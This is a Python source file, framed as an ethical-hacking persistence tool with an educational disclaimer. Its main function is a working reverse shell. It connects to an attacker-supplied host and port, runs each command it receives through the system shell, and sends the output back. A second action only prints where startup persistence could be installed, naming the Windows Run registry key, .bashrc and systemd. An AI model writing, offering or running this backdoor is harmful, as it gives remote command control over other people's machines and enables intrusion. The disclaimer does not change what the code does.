import socket
import subprocess
import os

# Disclaimer: This code is for educational purposes only.
# Unauthorized access or damage to computer systems is illegal and unethical.

class PersistenceTool:
    def __init__(self, host, port):
        self.host = host
        self.port = port

    def run_backdoor(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((self.host, self.port))
            s.sendall(b"[+] Connected to backdoor.\n")

            while True:
                command = s.recv(1024).decode().strip()
                if command.lower() == 'exit':
                    break
                elif command.lower() == 'pwd':
                    s.sendall(os.getcwd().encode() + b'\n')
                else:
                    try:
                        output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
                        s.sendall(output + b'\n')
                    except Exception as e:
                        s.sendall(str(e).encode() + b'\n')
        except Exception as e:
            print(f"[-] Error: {e}")
        finally:
            if 's' in locals():
                s.close()

    def simulate_startup_persistence(self, script_path):
        print(f"[*] Simulating startup persistence for: {script_path}")
        print("    (In a real scenario, this would involve modifying system startup files or registry keys)")
        print("    Example: Adding a shortcut to the Startup folder or a registry run key.")
        print("    For Windows: HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run")
        print("    For Linux: Adding to .bashrc, .profile, or systemd services.")
        print("[+] Persistence simulation complete. The script would run on system startup.")

if __name__ == "__main__":
    import argparse

    parser = argparse.ArgumentParser(description="Persistence Tool for Ethical Hacking Simulation")
    parser.add_argument("action", choices=["backdoor", "startup"], help="Action to perform: 'backdoor' or 'startup'")
    parser.add_argument("--host", help="Host for backdoor connection")
    parser.add_argument("--port", type=int, help="Port for backdoor connection")
    parser.add_argument("--script_path", help="Path to script for startup persistence simulation")

    args = parser.parse_args()

    tool = PersistenceTool("127.0.0.1", 4444) # Default values, can be overridden by args

    if args.action == "backdoor":
        if not args.host or not args.port:
            parser.error("--host and --port are required for 'backdoor' action")
        tool = PersistenceTool(args.host, args.port)
        print(f"[*] Running backdoor, connecting to {args.host}:{args.port}...")
        tool.run_backdoor()
    elif args.action == "startup":
        if not args.script_path:
            parser.error("--script_path is required for 'startup' action")
        tool.simulate_startup_persistence(args.script_path)